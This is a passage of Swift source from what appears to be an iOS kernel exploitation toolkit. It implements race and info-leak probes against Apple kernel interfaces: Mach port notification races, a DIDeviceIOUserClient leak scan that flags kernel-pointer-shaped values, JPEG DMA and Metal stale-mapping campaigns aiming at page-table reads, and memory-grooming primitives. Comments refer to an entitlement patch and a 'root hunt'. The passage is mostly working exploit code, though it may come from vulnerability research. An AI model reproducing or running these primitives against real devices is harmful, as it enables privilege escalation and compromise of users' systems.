                         + " ok=\(insOk) dup=\(insDup) err=\(insErr)")
            lines.append("    rc histogram: badArg(0xe00002c2)=\(insBadArg)"
                         + " notReady(0xe00002d8)=\(insNotReady)"
                         + " notOpen(0xe00002bc)=\(insNotOpen)"
                         + " other=\(insOther)")
            if !otherCodeHistogram.isEmpty {
                let detail = otherCodeHistogram
                    .sorted { lhs, rhs in lhs.value > rhs.value }
                    .prefix(8)
                    .map { String(format: "0x%08x=%d", $0.key, $0.value) }
                    .joined(separator: " ")
                lines.append("    other return codes: \(detail)")
            }
            if insNotReady > 0 {
                lines.append("    [!!] 0xe00002d8 = kIOReturnNotReady: the 27.2"
                             + " not-ready guard is PRESENT (unexpected on 24A446)")
            }
        }
        lines.append("  surface create+drop: \(created)")
        lines.append("  lookups: \(looked)  (misses \(lookMiss))")
        lines.append("  survived: no panic. The race did not fire in this window;")
        lines.append("  it proves nothing either way, and is safe to repeat.")
        return lines.joined(separator: "\n") + "\n"
    }


    // Drives the §6 campaign with JPEGDmaClient: real s1 submissions through
    // the AppleJPEGDriver user client, whose source and destination frames are
    // OUR mmap'd pages, so the §4B reclaim happens underneath a mapping the
    // driver took while the frame was still live — the ordering `bgrace` below
    // lacked (it reclaimed a page the driver had never been shown, so no stale
    // mapping could exist to observe).
    //
    // Requires stage C's JPEG entitlement patch (the s8 gate bit at
    // [uc+0x108]): without it the preflight fails on s8 = 0xe00002bc and this
    // command says so instead of running a campaign that cannot form the
    // condition.
    //
    // This route's readout is an encoded bitstream, not page-table bytes, so
    // the campaign's `hits` stay 0 here BY CONSTRUCTION — a hit would require a
    // structured PTE readback, which this client cannot produce. The §4B signal
    // on this route is the destination content-class comparison (staleRead vs
    // re-prepared), printed below.
    // MARK: - DIDeviceIOUserClient F1 info-leak probe
    //
    // Calls AppleDiskImageDevice / DIDeviceIOUserClient sel[6]:
    //   inScalar=[counter], outStruct=0xc58 (3160 bytes)
    // On the COPY path (device_count > counter) the kernel copies 3160 bytes
    // from device_obj+0x9c+counter*0xc58 to userspace with no dst-zeroing [O].
    // The output is scanned for non-zero bytes; structured (non-zero, non-pad)
    // content in expected-padding regions would confirm the info-leak [I].
    //
    // Service may be absent without a mounted disk image. `dirace` without a
    // prior `probe -didevice` will report the absent-service case cleanly.

    // ---------------------------------------------------------------- ipcrace
    // Stimulus for the port-request-table free path (see
    // results/ipc_request_table_write_localized_2026-11-28.md). Registers
    // send-possible / dead-name notification requests on a fresh port, sends to
    // it from helper threads, then destroys the receive right so the request
    // free path runs concurrently with the send path.
    private func ipcSendEmpty(_ port: mach_port_t) -> Bool {
        var msg = mach_msg_header_t()
        msg.msgh_bits = mach_msg_bits_t(UInt32(MACH_MSG_TYPE_COPY_SEND))
        msg.msgh_size = mach_msg_size_t(MemoryLayout<mach_msg_header_t>.size)
        msg.msgh_remote_port = port
        msg.msgh_local_port = 0
        msg.msgh_id = 0
        return mach_msg(&msg, MACH_SEND_MSG, msg.msgh_size, 0, 0, 0, 0) == KERN_SUCCESS
    }

    private func cmdIpcRace(args: [String]) -> String {
        // ipcrace [ITERS] [MODE: sp|dead|mix] [SENDERS]
        let iters    = max(1, min(1_000_000, args.first.flatMap { Int($0) } ?? 20000))
        let mode     = args.count > 1 ? args[1] : "mix"
        let nsenders = max(1, min(4, args.count > 2 ? (Int(args[2]) ?? 1) : 1))
        let task = mach_task_self_

        var notify: mach_port_t = 0
        guard mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &notify) == KERN_SUCCESS else {
            return "ipcrace: notify port alloc failed\n"
        }
        _ = mach_port_insert_right(task, notify, notify, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
        let NOTIFY_NO_SENDERS: mach_msg_id_t    = 67
        let NOTIFY_DEAD_NAME: mach_msg_id_t     = 69
        let NOTIFY_SEND_POSSIBLE: mach_msg_id_t = 70

        var created = 0, reqs = 0, sent = 0, destroyed = 0, errs = 0, done = 0
        var sharedPort: mach_port_t = 0
        var stopFlag = false
        let lock = NSLock()
        let t0 = Date()

        var senders: [Thread] = []
        for _ in 0..<nsenders {
            let th = Thread {
                while true {
                    lock.lock(); let p = sharedPort; let s = stopFlag; lock.unlock()
                    if s { break }
                    if p != 0 { _ = self.ipcSendEmpty(p) }
                }
            }
            th.stackSize = 512 * 1024
            th.start()
            senders.append(th)
        }

        for _ in 0..<iters {
            done += 1
            var p: mach_port_t = 0
            guard mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS else { errs += 1; continue }
            created += 1
            _ = mach_port_insert_right(task, p, p, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
            lock.lock(); sharedPort = p; lock.unlock()

            var prev: mach_port_t = 0
            if mode != "dead" {
                _ = mach_port_request_notification(task, p, NOTIFY_SEND_POSSIBLE, 0, notify,
                                                   mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND_ONCE), &prev)
                reqs += 1
            }
            if mode != "sp" {
                _ = mach_port_request_notification(task, p, NOTIFY_DEAD_NAME, 0, notify,
                                                   mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND_ONCE), &prev)
                reqs += 1
                _ = mach_port_request_notification(task, p, NOTIFY_NO_SENDERS, 0, notify,
                                                   mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND_ONCE), &prev)
                reqs += 1
            }

            for _ in 0..<2 where self.ipcSendEmpty(p) { sent += 1 }

            if mach_port_destroy(task, p) == KERN_SUCCESS { destroyed += 1 }
            lock.lock(); sharedPort = 0; lock.unlock()
        }
        lock.lock(); stopFlag = true; lock.unlock()
        for th in senders { _ = th }

        let dt = Date().timeIntervalSince(t0)
        return String(format: "ipcrace %@: iters=%d created=%d requests=%d sent=%d destroyed=%d errs=%d wall=%.2fs rate=%.0f/s\n",
                      mode, done, created, reqs, sent, destroyed, errs, dt, Double(done) / max(dt, 0.001))
    }

    private func cmdDIRace(args: [String]) -> String {
        let iters   = args.first.flatMap            { Int($0) } ?? 8
        let rounds  = args.dropFirst().first.flatMap { Int($0) } ?? 2
        let maxCtr  = args.dropFirst(2).first.flatMap { UInt64($0) } ?? 32

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "dirace: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fCM    = dlsym(kit, "IOConnectCallMethod") else {
            return "dirace: IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet   = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen  = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let callM   = unsafeBitCast(fCM, to: (@convention(c)
            (UInt32, UInt32,
             UnsafePointer<UInt64>?, UInt32, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
             UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

        guard let dict = ioMatch("AppleDiskImageDevice") else {
            return "dirace: IOServiceMatching failed\n"
        }
        let svc = ioGet(0, dict)
        guard svc != 0 else {
            return "dirace: no AppleDiskImageDevice instance (no disk image mounted)\n" +
                   "  → mount a disk image first, then re-run\n"
        }

        // Try types 0-7 to find a working connection
        var conn: UInt32 = 0
        var openType: UInt32 = 0xFF
        for t: UInt32 in 0..<8 {
            var c: UInt32 = 0
            if ioOpen(svc, task, t, &c) == 0 && c != 0 {
                conn = c; openType = t; break
            }
        }
        guard conn != 0 else {
            return "dirace: IOServiceOpen types 0-7 all failed (entitlement gated?)\n"
        }
        defer { _ = ioClose(conn) }

        var lines = [String]()
        lines.append(String(format: "dirace: svc=0x%x type=%u conn=0x%x iters=%d rounds=%d maxCtr=%llu",
                            svc, openType, conn, iters, rounds, maxCtr))
        lines.append("  sel[6] dispatch table [O] 0xfffffff007d685a8 — inSc=1 outSt=0xc58 (3160 B)")
        lines.append("  copy path fires when device_count > counter_arg [O]")

        var totalCopyHits = 0
        var totalLeakBytes = 0

        for round in 1...rounds {
            for iter in 1...iters {
                for counter in 0..<maxCtr {
                    var inSc = counter
                    // 0xCC fill: distinguishes unwritten bytes from zero-initialized
                    var outBuf = [UInt8](repeating: 0xCC, count: 0xc58)
                    var outSize = 0xc58
                    var outScCnt: UInt32 = 0
                    var outSc = UInt64(0)
                    let kr = callM(conn, 6,
                                   &inSc, 1, &outSc, &outScCnt,
                                   nil, 0, &outBuf, &outSize)
                    guard kr == 0 else {
                        lines.append(String(format: "  r%d i%d ctr%llu: kr=0x%08x (not success)",
                                            round, iter, counter, UInt32(bitPattern: kr)))
                        break  // stop counter scan for this iter on error
                    }
                    // Count bytes that differ from our 0xCC fill (kernel wrote them)
                    let writtenBytes = outBuf.prefix(outSize).filter { $0 != 0xCC }.count
                    // Count non-zero written bytes (actual data vs kernel-zeroed)
                    let nonZeroBytes = outBuf.prefix(outSize).filter { $0 != 0xCC && $0 != 0x00 }.count
                    // First non-zero written offset
                    let firstNZ = outBuf.prefix(outSize).firstIndex(where: { $0 != 0xCC && $0 != 0x00 }) ?? -1
                    // Count 0xCC bytes remaining (unwritten regions = kernel didn't touch them)
                    let unwrittenBytes = outBuf.prefix(outSize).filter { $0 == 0xCC }.count

                    if writtenBytes > 0 {
                        totalCopyHits += 1
                        totalLeakBytes += nonZeroBytes
                        lines.append(String(format:
                            "  r%d i%d ctr%llu: COPY written=%d nonZero=%d unwritten=%d firstNZ=0x%03x",
                            round, iter, counter, writtenBytes, nonZeroBytes, unwrittenBytes, firstNZ))
                        if nonZeroBytes > 0 && firstNZ >= 0 {
                            // Show 32 bytes around the first non-zero field
                            let start = max(0, firstNZ & ~7)
                            let end   = min(outSize, start + 64)
                            let slice = outBuf[start..<end].map { String(format: "%02x", $0) }.joined(separator: " ")
                            lines.append("    leak preview [+0x\(String(format: "%03x", start))]: \(slice)")
                            // Heuristic: check if any 8-byte aligned value looks like a kernel pointer
                            for off in stride(from: start, to: end - 7, by: 8) {
                                let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: off, as: UInt64.self) }
                                if v & 0xFFFFFF0000000000 == 0xFFFFFF0000000000 {
                                    lines.append(String(format: "    [+0x%03x] KERNEL-PTR-SHAPE 0x%016llx", off, v))
                                }
                            }
                        }
                        break  // found live data, don't scan higher counters this iter
                    } else {
                        // All 0xCC or all zero — either bzero path or no data yet
                        lines.append(String(format:
                            "  r%d i%d ctr%llu: ZERO/EMPTY written=%d unwritten=%d",
                            round, iter, counter, writtenBytes, unwrittenBytes))
                        if counter == maxCtr - 1 {
                            lines.append("    → all counters returned empty (device_count may be 0)")
                        }
                    }
                }
            }
        }

        lines.append(String(format: "dirace summary: copyHits=%d totalNonZeroBytes=%d",
                            totalCopyHits, totalLeakBytes))
        if totalCopyHits == 0 {
            lines.append("  no copy-path trigger observed — device may be idle (no I/O in flight)")
            lines.append("  try: initiate disk image I/O then re-run dirace")
        } else if totalLeakBytes == 0 {
            lines.append("  copy path triggered but output fully zeroed — struct may be zero-initialized")
        } else {
            lines.append("  NON-ZERO bytes in copy-path output — info-leak candidate CONFIRMED [O]")
            lines.append("  compare non-zero offsets against expected struct layout to assess severity")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdJRace(args: [String]) -> String {
        let iterations = args.first.flatMap { Int($0) } ?? 6
        let rounds = args.dropFirst().first.flatMap { Int($0) } ?? 2
        let modes = ["unmap", "dontneed", "freereusable", "pressure", "dontneed-dst"]
        var mode = args.dropFirst(2).first ?? "unmap"
        if !modes.contains(mode) { mode = "unmap" }
        var lines = ["jrace — §4B/§4E JPEG campaign (iterations \(iterations), " +
                     "rounds \(rounds), mode \(mode))"]
        let client = JPEGDmaClient()
        client.formationMode = mode
        do {
            try client.preflight()
        } catch {
            lines.append("  preflight failed: \(error)")
            lines.append("  → JPEG session blocked (ent gate). Needs kernel write + stage C patch")
            lines.append("    (not available from app alone — docs/OPERATIONAL_TRUTH.md). No campaign run.")
            return lines.joined(separator: "\n") + "\n"
        }
        lines.append("  §4A: IOServiceOpen + s8 session start OK — real JPEG DMA submission path")
        let t0 = Date()
        do {
            let core = ExploitCore(client: client)
            let (out, _) = try core.campaign(iterations: iterations, rounds: rounds)
            lines.append(contentsOf: out.map { "  " + $0 })
        } catch {
            lines.append("  core failed: \(error)")
        }
        lines.append("  §4B release observed: staleRead \(client.staleReadTrials), " +
                     "re-prepared \(client.rePreparedTrials), " +
                     "releaseNoop \(client.releaseNoopTrials)")
        lines.append(client.staleReadTrials > 0
            ? "  ⚡ staleRead > 0 — the device read a frame it no longer owned: " +
              "THE §4B CONDITION FORMED [O]"
            : "  no stale read observed: every fire saw either a re-prepared mapping " +
              "or a release that never happened")
        lines.append("  §4E: dstWrite trials \(client.destWriteTrials) — a tolerated write is a " +
                     "miss; a write into a retyped/protected frame panics (that panic is the hit)")
        if let f = client.formationLog.first { lines.append("  formation[0]: \(f)") }
        for code in Set(client.submitCodes).sorted() {
            let n = client.submitCodes.filter { $0 == code }.count
            lines.append("  submit code \(JPEGUserClient.describe(code)) ×\(n)")
        }
        lines.append(String(format: "  wall: %.1fs", Date().timeIntervalSince(t0)))
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - madvprobe command (§4B reclaim-primitive matrix)
    // Whether an madvise primitive actually RETURNS a physical frame while the
    // VA stays valid is the precondition for the whole §4B stale-mapping
    // condition, and it is build-specific. This measures each candidate on the
    // device against a control, instead of assuming:
    //
    //   own   — after the primitive, does OUR VA still read the canary?
    //           (INTACT = the frame was never released)
    //   reuse — do any of N freshly mmap'd pages contain the canary? A fresh
    //           anonymous mapping is zero-filled, so the canary can only appear
    //           there if the frame was really returned to the free list and
    //           handed straight back out.
    //
    // A primitive showing own=wiped, reuse=0 has merely zeroed the VA (e.g.
    // re-faulted onto the shared zero page). That is NOT a frame release, and
    // building the §4B groom on it produces exactly the "contents survived /
    // nothing was reclaimed" observations this lab kept hitting.
    private func cmdMadvProbe(args: [String]) -> String {
        let page = Int(vm_page_size)
        let arenas = args.first.flatMap { Int($0) } ?? 256

        struct Probe {
            let name: String
            let dropsVA: Bool
            let run: (UnsafeMutableRawPointer, Int) -> Void
        }
        let probes: [Probe] = [
            Probe(name: "control-none", dropsVA: false, run: { _, _ in }),
            Probe(name: "DONTNEED(4)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 4) }),
            Probe(name: "FREE(5)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 5) }),
            Probe(name: "FREE_REUSABLE(7)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 7) }),
            Probe(name: "REUSABLE(7)+REUSE(8)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 7); _ = Darwin.madvise(p, n, 8) }),
            Probe(name: "REUSE(8)-alone", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 8) }),
            Probe(name: "PAGEOUT(10)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 10) }),
            Probe(name: "ZERO(11)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 11) }),
            Probe(name: "munmap(control)", dropsVA: true, run: { _, _ in }),
        ]

        var lines = ["madvprobe — §4B reclaim-primitive matrix " +
                     "(page=\(page), scan=\(arenas) fresh pages)"]
        lines.append("  own=INTACT → the frame was never released · reuse>0 → " +
                     "the frame really came back to the free list")
        for (idx, probe) in probes.enumerated() {
            guard let base = mmap(nil, page, PROT_READ | PROT_WRITE,
                                  MAP_ANON | MAP_PRIVATE, -1, 0),
                  Int(bitPattern: base) != -1 else {
                lines.append("  \(probe.name): mmap failed errno=\(errno)")
                continue
            }
            var needle = [UInt8](Core.canaryPrefix)
            needle += [0x4D, 0x50, UInt8(idx), 0x00]      // 16 unique bytes
            let blocks = page / needle.count
            let b = base.assumingMemoryBound(to: UInt8.self)
            for i in 0..<blocks {
                for j in 0..<needle.count { b[i * needle.count + j] = needle[j] }
            }

            probe.run(base, page)

            var ownText = "<VA dropped>"
            if !probe.dropsVA {
                let same = (0..<needle.count).allSatisfy { b[$0] == needle[$0] }
                ownText = same ? "INTACT" : String(format: "wiped(0x%02x)", b[0])
            }

            var reuse = 0
            if let arena = mmap(nil, arenas * page, PROT_READ | PROT_WRITE,
                                MAP_ANON | MAP_PRIVATE, -1, 0),
               Int(bitPattern: arena) != -1 {
                needle.withUnsafeBytes { nb in
                    for i in 0..<arenas {
                        if memmem(arena + i * page, page, nb.baseAddress!, needle.count) != nil {
                            reuse += 1
                        }
                    }
                }
                munmap(arena, arenas * page)
            }
            munmap(base, page)
            lines.append("  \(probe.name): own=\(ownText) reuse=\(reuse)/\(arenas)")
        }
        lines.append("  verdict: a primitive that reports own=wiped AND reuse=0 " +
                     "only zeroed the VA — do not build the §4B groom on it")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - gcprobe command (§4B decisive wiring / recycling test)
    //
    // The noCopy arm's readback is CANARY after munmap, and that one
    // observation is ambiguous: the frame may be WIRED (Metal pinned it, so
    // munmap dropped only the VA) or it may be RELEASED but not recycled
    // before the fire. The MADV_DONTNEED "wiring-probe" that first suggested
    // "WIRED" was invalid — DONTNEED is a global no-op on this build — so the
    // question was never actually answered, and the whole noCopy route (the
    // only §4B arm that completes) rests on it.
    //
    // This answers it directly and without relying on madvise semantics:
    //
    //   1. mmap a multi-page anon region R, canary-fill it.
    //   2. Wrap it with makeBuffer(bytesNoCopy:) so AGX takes a DART mapping.
    //   3. Prime blit B -> dst (the device reads R through the mapping; a
    //      canary readback proves the mapping is real).
    //   4. munmap R and record the phys_footprint drop (a wire ref keeps the
    //      frames accounted; a real free drops them).
    //   5. HEAVY groom: drill HOLD_MB of fresh anonymous pages painted with a
    //      pattern, then SPRAY sparse page-table zones. Any page drawn from
    //      the free list is now visibly ours.
    //   6. Fire blit B -> dst2 and classify what the device read:
    //        canary     -> R was NEVER reusable        => WIRED. noCopy is dead.
    //        pattern    -> R was released, reused as a data page (reachable).
    //        structured -> §4D HIT: R reused as a page-table page.
    //        zeros      -> released + reused zero-filled (reachable).
    //        other      -> something else occupies the frame.
    //
    // A canary hit is decisive for wiring ONLY because the grow really
    // happened; the held-MB and footprint columns bound the pressure applied,
    // so a null result is reported with its coverage, never as proof.
    private func physFootprint() -> UInt64 {
        var info = task_vm_info_data_t()
        var count = mach_msg_type_number_t(
            MemoryLayout<task_vm_info_data_t>.size / MemoryLayout<integer_t>.size)
        let kr = withUnsafeMutablePointer(to: &info) {
            $0.withMemoryRebound(to: integer_t.self, capacity: Int(count)) {
                task_info(mach_task_self_, task_flavor_t(TASK_VM_INFO), $0, &count)
            }
        }
        return kr == KERN_SUCCESS ? UInt64(info.phys_footprint) : 0
    }

    /// Per-task VM accounting (TASK_VM_INFO), in bytes. Reported as a proxy,
    /// not as proof: `resident` counts the task's mapped+present pages, and
    /// `device` is the task's device/IOKit ledger. A `bytesNoCopy` bind that
    /// hands our pages to an IOSurface/IOMemoryDescriptor shows up as a
    /// resident+device step that `munmap` does NOT undo when the descriptor
    /// keeps the backing wired. (Deliberately NOT host_statistics64: the
    /// system-wide free/wire counters were observed not to move across a
    /// 1.4 GB groom, so they are not trustworthy at this granularity on this
    /// runtime and were removed rather than reported.)
    private func taskVM() -> (resident: UInt64, internal_: UInt64,
                              device: UInt64, footprint: UInt64) {
        var info = task_vm_info_data_t()
        var count = mach_msg_type_number_t(
            MemoryLayout<task_vm_info_data_t>.size / MemoryLayout<integer_t>.size)
        let kr = withUnsafeMutablePointer(to: &info) {
            $0.withMemoryRebound(to: integer_t.self, capacity: Int(count)) {
                task_info(mach_task_self_, task_flavor_t(TASK_VM_INFO), $0, &count)
            }
        }
        guard kr == KERN_SUCCESS else { return (0, 0, 0, 0) }
        return (UInt64(info.resident_size), UInt64(info.internal),
                UInt64(info.device), UInt64(info.phys_footprint))
    }

    private func cmdGCProbe(args: [String]) -> String {
        let holdMB = args.first.flatMap { Int($0) } ?? 2048
        let sprayZones = args.dropFirst().first.flatMap { Int($0) } ?? 4096
        // Ordering under test. "early" frees R first, then applies pressure
        // (tests whether brute pressure ever reaches a frame freed early);
        // "late" drains the free list FIRST and frees R into the shallow head
        // (tests head-of-list reuse — the ordering that can actually land R in
        // a fresh page-table page).
        let mode = (args.count > 2 ? args[2] : "late").lowercased()
        // R size in KB (arg 4). Bigger R makes the wire-count delta unambiguous.
        let rKB = args.count > 3 ? (Int(args[3]) ?? 4096) : 4096
        let page = Int(vm_page_size)

        var lines = ["gcprobe — §4B decisive wiring/recycling test " +
                     "(hold=\(holdMB)MB spray=\(sprayZones) zones, order=\(mode), page=\(page))"]

        guard let dev = MTLCreateSystemDefaultDevice() else {
            return lines.joined(separator: "\n") + "\n  no MTLDevice (AGX unreachable)\n"
        }
        guard let queue = dev.makeCommandQueue() else {
            return lines.joined(separator: "\n") + "\n  no MTL command queue\n"
        }

        // R must be many frames so the wire-vs-free decision is visible in the
        // footprint and in the system wire count.
        let len = rKB * 1024
        guard let R = mmap(nil, len, PROT_READ | PROT_WRITE,
                           MAP_ANON | MAP_PRIVATE, -1, 0),
              Int(bitPattern: R) != -1 else {
            return lines.joined(separator: "\n") + "\n  mmap R failed errno=\(errno)\n"
        }

        // Unique 16-byte needle, repeated across R.
        var needle = [UInt8](Core.canaryPrefix)          // 12 bytes
        needle += [0x47, 0x43, 0x50, 0x00]               // 'G','C','P',0
        let needleData = Data(needle)
        let blocks = len / needle.count
        let rb = R.assumingMemoryBound(to: UInt8.self)
        for i in 0..<blocks {
            for j in 0..<needle.count { rb[i * needle.count + j] = needle[j] }
        }
        let f0 = physFootprint()
        let v0 = taskVM()
        let rPages = UInt64(len / page)

        guard let B = dev.makeBuffer(bytesNoCopy: R, length: len,
                                     options: .storageModeShared, deallocator: nil) else {
            munmap(R, len)
            return lines.joined(separator: "\n") + "\n  makeBuffer(bytesNoCopy:) failed\n"
        }
        let fBind = physFootprint()
        let vBind = taskVM()
        guard let dst = dev.makeBuffer(length: len, options: .storageModeShared),
              let dst2 = dev.makeBuffer(length: len, options: .storageModeShared),
              let dst3 = dev.makeBuffer(length: len, options: .storageModeShared) else {
            munmap(R, len)
            return lines.joined(separator: "\n") + "\n  dst buffer alloc failed\n"
        }
        memset(dst.contents(), 0, len)
        memset(dst2.contents(), 0, len)
        memset(dst3.contents(), 0, len)

        func blit(_ from: MTLBuffer, _ to: MTLBuffer) throws {
            guard let cb = queue.makeCommandBuffer(),
                  let enc = cb.makeBlitCommandEncoder() else {
                throw Fault(reason: "gcprobe: command buffer unavailable")
            }
            enc.copy(from: from, sourceOffset: 0, to: to, destinationOffset: 0, size: len)
            enc.endEncoding()
            cb.commit()
            cb.waitUntilCompleted()
            if let e = cb.error { throw Fault(reason: "gcprobe blit: \(e)") }
        }
        func head(_ b: MTLBuffer) -> Data { Data(bytes: b.contents(), count: needle.count) }

        // Phase 1: bind proof — device reads R as-is.
        do { try blit(B, dst) } catch {
            munmap(R, len)
            return lines.joined(separator: "\n") + "\n  prime blit failed: \(error)\n"
        }
        let primeOK = head(dst) == needleData

        // Phase 2: MUTATE R after the bind, before the fire. If the device
        // still reads the ORIGINAL canary, bytesNoCopy did not use our pages —
        // Metal copied the bytes and the mapping points at its private copy.
        memset(R, 0x77, len)
        do { try blit(B, dst2) } catch {
            munmap(R, len)
            return lines.joined(separator: "\n") + "\n  mutate blit failed: \(error)\n"
        }
        let mutationSeen = (head(dst2).allSatisfy { $0 == 0x77 })
        let bindMode = mutationSeen ? "direct (device reads our pages)"
                                    : "COPY (device reads Metal's own copy)"

        var held: [(UnsafeMutableRawPointer, Int)] = []
        var heldMB = 0
        let chunk = 64 * 1024 * 1024
        func grow() {
            while heldMB + 64 <= holdMB {
                let avail = os_proc_available_memory()
                if avail > 0 && avail < 700 * 1024 * 1024 { break }
                guard let p = mmap(nil, chunk, PROT_READ | PROT_WRITE,
                                   MAP_ANON | MAP_PRIVATE, -1, 0),
                      Int(bitPattern: p) != -1 else { break }
                memset(p, 0x99, chunk)          // fault + paint every page
                held.append((p, chunk))
                heldMB += 64
            }
        }
        // Sparse PT spray: 32 MB spacing forces a fresh 16K-granule L3 page
        // table per zone; fault exactly one page per zone.
        let zone = 32 * 1024 * 1024
        var sprayed = 0
        var sprayErrno: Int32 = 0
        func spray() {
            for _ in 0..<sprayZones {
                guard let p = mmap(nil, zone, PROT_READ | PROT_WRITE,
                                   MAP_ANON | MAP_PRIVATE | MAP_NORESERVE, -1, 0),
                      Int(bitPattern: p) != -1 else { sprayErrno = errno; break }
                memset(p, 0x5a, 1)
                held.append((p, zone))
                sprayed += 1
            }
        }

        let f1 = physFootprint()
        let v1 = taskVM()
        let f2: UInt64
        var v2 = v1
        if mode == "early" {
            munmap(R, len)
            f2 = physFootprint()
            v2 = taskVM()
            grow()
            spray()
        } else {
            grow()
            munmap(R, len)
            f2 = physFootprint()
            v2 = taskVM()
            spray()
        }
        let f3 = physFootprint()
        let v3 = taskVM()

        // Phase 4: fire the device read again through the mapping.
        var verdict = "blit-failed"
        var detail = ""
        var pasText = ""
        do {
            try blit(B, dst3)
            let got = Data(bytes: dst3.contents(), count: len)
            let scan = Core.classifyPages(got, tag: needleData, pageSize: page)
            if Data(got.prefix(needle.count)) == needleData {
                verdict = "canary"
            } else if got.allSatisfy({ $0 == 0x77 }) {
                verdict = "pattern-0x77"
            } else if scan.structured > 0 {
                verdict = "structured"
                pasText = scan.pas.prefix(4).map { String(format: "%#llx", $0) }
                    .joined(separator: ",")
            } else if got.allSatisfy({ $0 == 0x99 }) {
                verdict = "pattern-0x99"
            } else if got.allSatisfy({ $0 == 0 }) {
                verdict = "zeros"
            } else {
                verdict = "other"
                detail = " head=" + got.prefix(16).map { String(format: "%02x", $0) }.joined()
            }
        } catch {
            verdict = "blit-error: \(error)"
        }

        lines.append(String(format: "  R=%d KB canary-filled · prime device-read %@",
                            len / 1024, primeOK ? "OK (mapping is real)" : "MISMATCH"))
        lines.append("  bind mode after in-place mutate: \(bindMode)")
        lines.append("  footprint KB: alloc=\(f0 / 1024) bind=\(fBind / 1024) " +
                     "preMunmap=\(f1 / 1024) postMunmap=\(f2 / 1024) postGroom=\(f3 / 1024)")
        let drop = f1 >= f2 ? (f1 - f2) / 1024 : 0
        lines.append("  munmap footprint drop = \(drop) KB " +
                     "(≈\(len / 1024) KB ⇒ freed; ≈0 ⇒ wired)")
        // Per-task accounting, in KB. `resident` steps up when the bind hands
        // our frames to a device descriptor, and stays up only if the backing
        // is retained past our munmap. This is a proxy, not proof — the
        // decisive column is the FIRE verdict below.
        func d(_ a: UInt64, _ b: UInt64) -> String {
            let x = Int64(b) - Int64(a)
            return (x >= 0 ? "+" : "") + "\(x / 1024)K"
        }
        let vr = "R=\(rPages)pg"
        lines.append("  task \(vr): resident0=\(v0.resident / 1024)K " +
                     "device0=\(v0.device / 1024)K | " +
                     "bind Δres=\(d(v0.resident, vBind.resident)) Δdev=\(d(v0.device, vBind.device)) | " +
                     "munmap Δres=\(d(v1.resident, v2.resident)) Δdev=\(d(v1.device, v2.device)) | " +
                     "groom Δres=\(d(v2.resident, v3.resident)) Δdev=\(d(v2.device, v3.device))")
        lines.append("  groom held=\(heldMB)MB + spray=\(sprayed) PT zones" +
                     (sprayErrno != 0 ? " (stopped errno=\(sprayErrno))" : ""))
        lines.append("  FIRE verdict: \(verdict)" +
                     (pasText.isEmpty ? "" : " pas=[\(pasText)]") + detail)

        switch verdict {
        case "canary":
            lines.append("  ⇒ The device still reads the ORIGINAL canary, which " +
                         "we overwrote with 0x77 — Metal copied the bytes: noCopy " +
                         "has no stale DART mapping to form §4B.")
        case "pattern-0x77":
            lines.append("  ⇒ R's frame was not re-drawn (still holds 0x77) under " +
                         "order=\(mode) with \(heldMB)MB held + \(sprayed) PT zones. " +
                         "Measured result (STATUS item 70): the frame never reaches " +
                         "the VM free list — the AGX/IOSurface descriptor built for " +
                         "the bytesNoCopy bind keeps the pages wired, so munmap drops " +
                         "only the task mapping. §4B cannot form on this route.")
        case "pattern-0x99":
            lines.append("  ⇒ RELEASED, reused as a DATA page: munmap returned the " +
                         "frame and the groom drew + painted it. noCopy premise holds.")
        case "zeros":
            lines.append("  ⇒ RELEASED, reused zero-filled: munmap returned the " +
                         "frame; it was drawn as an anon page. noCopy premise holds.")
        case "structured":
            lines.append("  ⇒ §4D HIT: the freed frame came back as a PAGE-TABLE " +
                         "page and the device read its PTEs through the stale " +
                         "mapping. This is the condition §4B needs.")
        case "other":
            lines.append("  ⇒ RELEASED but now holds other content — frame is " +
                         "reachable; inspect the head bytes.")
        default:
            lines.append("  ⇒ inconclusive — see error above.")
        }

        for (p, n) in held { munmap(p, n) }
        _ = B; _ = dst; _ = dst2; _ = dst3
        RaceTrace.trace("gcprobe[\(mode)]: bind=\(bindMode) verdict=\(verdict) " +
                        "drop=\(drop)KB held=\(heldMB)MB spray=\(sprayed)")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Five-track root hunt: SPTM race, NECP, IOSurface, IMF race, ImageIO ASTC.
